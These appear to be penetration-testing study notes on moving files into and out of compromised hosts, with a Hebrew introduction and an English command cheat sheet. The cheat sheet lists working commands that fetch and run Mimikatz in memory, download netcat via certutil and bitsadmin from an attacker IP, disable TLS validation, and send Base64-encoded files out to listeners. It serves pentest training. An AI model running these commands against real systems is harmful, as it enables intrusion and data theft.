# בדיקות חדירות והעברת קבצים: למה זה חשוב?

בוא נדמיין שאתה פורץ למערכת מחשב, כמו גנב שנכנס לבית. ברגע שאתה בפנים, אתה צריך להביא כלים נוספים כדי לבצע את המשימה שלך, נכון? זה בדיוק מהות העברת קבצים בבדיקות חדירות.

למה צריך להעביר קבצים בבדיקת חדירות?

העברת קבצים מאפשרת לבודק החדירות:

להעלות כלים: כלים כמו סקריפטים או תוכנות זדוניות, שיעזרו לך לחקור את המערכת לעומק, למצוא חולשות נוספות, ואולי אפילו להשתלט על המערכת במלואה.
לגנוב מידע: ברגע שאתה בפנים, אתה יכול להעביר קבצים רגישים מהמערכת אליך, כמו סיסמאות, מסמכים סודיים, או כל דבר אחר בעל ערך.
למה זה מאתגר?

מנהלי מערכות לא טיפשים. הם מתקינים הגנות שונות כדי למנוע ממך לבצע פעולות כאלה, כמו:

חומות אש: יכולות לחסום תעבורה לרשתות חיצוניות או ליציאות מסוימות, ובכך למנוע ממך להעביר קבצים החוצה או פנימה.
תוכנות אנטי-וירוס: יכולות לזהות ולחסום כלים או קבצים זדוניים שאתה מנסה להעביר.
מדיניות אבטחה: יכולות להגביל את ההרשאות שלך במערכת, ולמנוע ממך להריץ קבצים או תוכנות מסוימות.
לסיכום

העברת קבצים היא כמו משחק חתול ועכבר בין בודק החדירות למנהל המערכת. בודק החדירות צריך למצוא דרכים יצירתיות לעקוף את ההגנות ולהעביר את הקבצים שהוא צריך, בעוד שמנהל המערכת צריך להיות ערני ולעדכן את ההגנות כל הזמן.

בתרחיש שתיארת, למה העברת הקבצים הייתה כל כך קשה?

הגבלות תוכנה: מדיניות בקרת יישומים חסמה את PowerShell, שכלי נפוץ להעברת קבצים.
הגבלות רשת: חומת האש חסמה תעבורה ביציאות נפוצות כמו FTP ו-SMB, והגבלות תוכן חסמו גישה לאתרים כמו GitHub.
זה אילץ את בודק החדירות לחפש דרכים יצירתיות יותר להעביר קבצים, כמו שימוש ב- SMB לאחר שגילה שיציאה 445 פתוחה.

המפתח להצלחה בבדיקות חדירות הוא הבנה מעמיקה של מערכות ההפעלה, הרשת וההגנות השונות, כדי שתוכל למצוא את הדרך היצירתית ביותר לעקוף אותן ולהשיג את המטרה שלך.




## העברת קבצים ב-Windows: למה זה חשוב ואיך זה עובד?

העברת קבצים היא צעד קריטי עבור תוקפים ומגנים כאחד בסביבת Windows. תוקפים משתמשים בשיטות מגוונות להעברת קבצים כדי לבצע פעולות זדוניות ולהימנע מזיהוי, בעוד שמגנים צריכים להבין את השיטות הללו כדי לנטר וליצור מדיניות מתאימה כדי למנוע פגיעה.

### מדוע העברת קבצים חשובה?

לתוקפים: העברת קבצים מאפשרת להם להביא כלים (כמו סקריפטים או נוזקות) ולגנוב מידע מהמערכת שנפרצה.
למגנים: הבנת שיטות העברת הקבצים מאפשרת להם לנטר פעילות חשודה וליצור מדיניות אבטחה שתמנע העברות קבצים לא מורשות.
שיטות נפוצות להעברת קבצים ב-Windows

הורדת קבצים:

### PowerShell:
קידוד ופענוח Base64: שיטה נוחה להעברת קבצים קטנים ישירות דרך הטרמינל, ללא צורך בתקשורת רשת.
DownloadFile: הורדת קבצים ישירות מהאינטרנט באמצעות HTTP או HTTPS.
DownloadString (שיטה "חסרת קבצים"): הורדה והרצה של קוד ישירות בזיכרון, מבלי לשמור קבצים על הדיסק.
Invoke-WebRequest: הורדת קבצים מהאינטרנט, אך איטית יותר מ-DownloadFile.
SMB: שיתוף קבצים בין מחשבים ברשת המקומית באמצעות פרוטוקול SMB.
FTP: הורדת קבצים משרת FTP באמצעות לקוח FTP או PowerShell.
העלאת קבצים:

### PowerShell:

קידוד ופענוח Base64: העלאת קבצים מקודדים לשרת מרוחק ופענוחם שם.
Invoke-WebRequest או Invoke-RestMethod: בניית פונקציית העלאה והעברת קבצים לשרת אינטרנט שמקבל העלאות.
העלאת Base64 דרך האינטרנט: שליחת קובץ מקודד כבקשת POST לשרת ופענוח בצד השרת.
SMB: העלאת קבצים לשיתוף SMB או לשרת WebDAV (SMB מעל HTTP).
FTP: העלאת קבצים לשרת FTP באמצעות PowerShell או לקוח FTP.


נקודות חשובות:

הגנות אבטחה: מנהלי מערכות יכולים להקשות על העברת קבצים על ידי חסימת יציאות מסוימות, סינון תוכן אינטרנט, הגבלת הרשאות משתמשים ועוד. תוקפים צריכים להיות מודעים להגנות אלו ולמצוא דרכים לעקוף אותן.
"מתקפות חסרות קבצים": מתקפות אלו מנצלות כלים לגיטימיים של מערכת ההפעלה כדי להוריד ולהריץ קוד זדוני ישירות בזיכרון, מבלי לכתוב קבצים לדיסק. זה מקשה על זיהוי המתקפה על ידי תוכנות אנטי-וירוס.
לסיכום:

העברת קבצים היא כלי רב עוצמה עבור תוקפים ומגנים כאחד. הבנת השיטות השונות להעברת קבצים, כמו גם ההגנות האפשריות, היא קריטית עבור שני הצדדים. תוקפים יכולים להשתמש בידע זה כדי לבצע פעולות זדוניות בצורה יעילה יותר, בעוד שמגנים יכולים להשתמש בו כדי לזהות ולחסום מתקפות פוטנציאליות.


![image](https://github.com/user-attachments/assets/2f985e6d-7f0a-407a-9b9c-53571decba59)


#   Cheat Sheet

Download a file with PowerShell

` Invoke-WebRequest https://<snip>/PowerView.ps1 -OutFile PowerView.ps1	`

Execute a file in memory using PowerShell

`IEX (New-Object Net.WebClient).DownloadString('https://<snip>/Invoke-Mimikatz.ps1')`

Upload a file with PowerShell
`Invoke-WebRequest -Uri http://10.10.10.32:443 -Method POST -Body $b64	`

Download a file using Bitsadmin

`bitsadmin /transfer n http://10.10.10.32/nc.exe C:\Temp\nc.exe`

Download a file using Certutil

`certutil.exe -verifyctl -split -f http://10.10.10.32/nc.exe	`



Download a file using Wget

`wget https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh -O /tmp/LinEnum.sh	`

Download a file using cURL

`curl -o /tmp/LinEnum.sh https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh	`

 Download a file using PHP
`php -r '$file = file_get_contents("https://<snip>/LinEnum.sh"); file_put_contents("LinEnum.sh",$file);'`

Upload a file using SCP
`scp C:\Temp\bloodhound.zip user@10.10.10.150:/tmp/bloodhound.zip`

Download a file using SCP

`scp user@target:/tmp/mimikatz.exe C:\Temp\mimikatz.exe	`

Invoke-WebRequest using a Chrome User Agent

`Invoke-WebRequest http://nc.exe -UserAgent [Microsoft.PowerShell.Commands.PSUserAgent]::Chrome -OutFile "nc.exe"	`

## PowerShell Base64 Encode & Decode

Encode on Linux: `cat [file] | base64 -w 0`
Decode on Windows: `[IO.File]::WriteAllBytes("[path]", [Convert]::FromBase64String("[base64_string]"))`
Verify MD5 Hash: `(Linux): md5sum [file]`
Verify MD5 Hash `(Windows): Get-FileHash [path] -Algorithm md5`


Explanation: Encodes a file into a base64 string on Linux, then decodes it back to a file on Windows. Useful for small files and when network restrictions are in place.

## PowerShell Web Downloads

Download File:` (New-Object Net.WebClient).DownloadFile('[URL]', '[local_path]')`
Fileless Execution:` IEX (New-Object Net.WebClient).DownloadString('[URL]')`
Invoke-WebRequest: `Invoke-WebRequest [URL] -OutFile [local_path]`
Bypass IE Configuration Error: `Invoke-WebRequest [URL] -UseBasicParsing | IEX`
Bypass SSL/TLS Errors: `[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}`
Explanation: Leverages HTTP/HTTPS to download files or execute scripts directly from the web.
SMB Downloads

Create SMB Server (Linux): `sudo impacket-smbserver [share_name] [share_path]`
Optional: `Set Username/Password: -user [username] -password [password]`
Copy from SMB Server (Windows): `copy \\\[IP]\\[share_name]\\[file] [local_path]`
Mount SMB Share (Windows): `net use [drive_letter]: \\\[IP]\\[share_name] /user:[username] [password]`
Explanation: Sets up an SMB server on the attacker's machine to share files with the Windows target.
FTP Downloads

Install FTP Server (Linux): `sudo pip3 install pyftpdlib`
Start FTP Server: `sudo python3 -m pyftpdlib --port 21 (Anonymous access by default)`
Download with PowerShell:` (New-Object Net.WebClient).DownloadFile('ftp://[IP]/[file]', '[local_path]')`


Download with FTP Client (Command File):
`Create ftpcommand.txt:`
`open [IP]`
`USER anonymous`
`binary`
`GET [remote_file]`
`bye`
Execute: `ftp -v -n -s:ftpcommand.txt`

Explanation: Uses the FTP protocol to transfer files from an FTP server to the Windows target.
Upload Operations

PowerShell Base64 Encode & Decode

Encode on Windows:` [Convert]::ToBase64String((Get-Content -path "[path]" -Encoding byte))`
Decode on Linux:` echo [base64_string] | base64 -d -w 0 > [file]`
Verify MD5 Hash (Windows):` Get-FileHash [path] -Algorithm md5 | select Hash`
Verify MD5 Hash (Linux):` md5sum [file]`

Explanation: Encodes a file on Windows into a base64 string, then decodes it back to a file on Linux.
PowerShell Web Uploads

Install Upload Server (Linux):` pip3 install uploadserver`
Start Upload Server: `python3 -m uploadserver`

Download PowerShell Upload Script: `IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/juliourena/plaintext/master/Powershell/PSUpload.ps1')   `
Upload File:` Invoke-FileUpload -Uri http://[IP]:8000/upload -File [local_path]`

Base64 Upload with Netcat:
On Windows:
`Encode: $b64 = [System.convert]::ToBase64String((Get-Content -Path '[path]' -Encoding Byte))`
Send:` Invoke-WebRequest -Uri http://[IP]:[port]/ -Method POST -Body $b64`
On Linux:
` nc -lvnp [port] (Receive and decode the base64 data)`

Explanation: Uses HTTP POST requests to upload files or base64 encoded data to a web server.
SMB Uploads

Set up WebDAV Server (Linux):
`sudo pip3 install wsgidav cheroot`
`sudo wsgidav --host=0.0.0.0 --port=80 --root=[share_path] --auth=anonymous`
Upload with SMB/WebDAV (Windows):` copy [local_path] \\\[IP]\DavWWWRoot\ or copy [local_path] \\\[IP]\\[share_folder]\`

Explanation: Uses WebDAV to enable SMB-like file uploads over HTTP when direct SMB is blocked.
FTP Uploads

Start FTP Server with Write Access: `sudo python3 -m pyftpdlib --port 21 --write`

Upload with PowerShell: ` (New-Object Net.WebClient).UploadFile('ftp://[IP]/[remote_path]', '[local_path]')`
Upload with FTP Client (Command File):
Create ftpcommand.txt:
`open [IP]`
`USER anonymous`
`binary`
`PUT [local_path]`
`bye`
Execute: ftp -v -n -s:ftpcommand.txt
Explanation: Uses the FTP protocol to upload files from the Windows target to the FTP server.
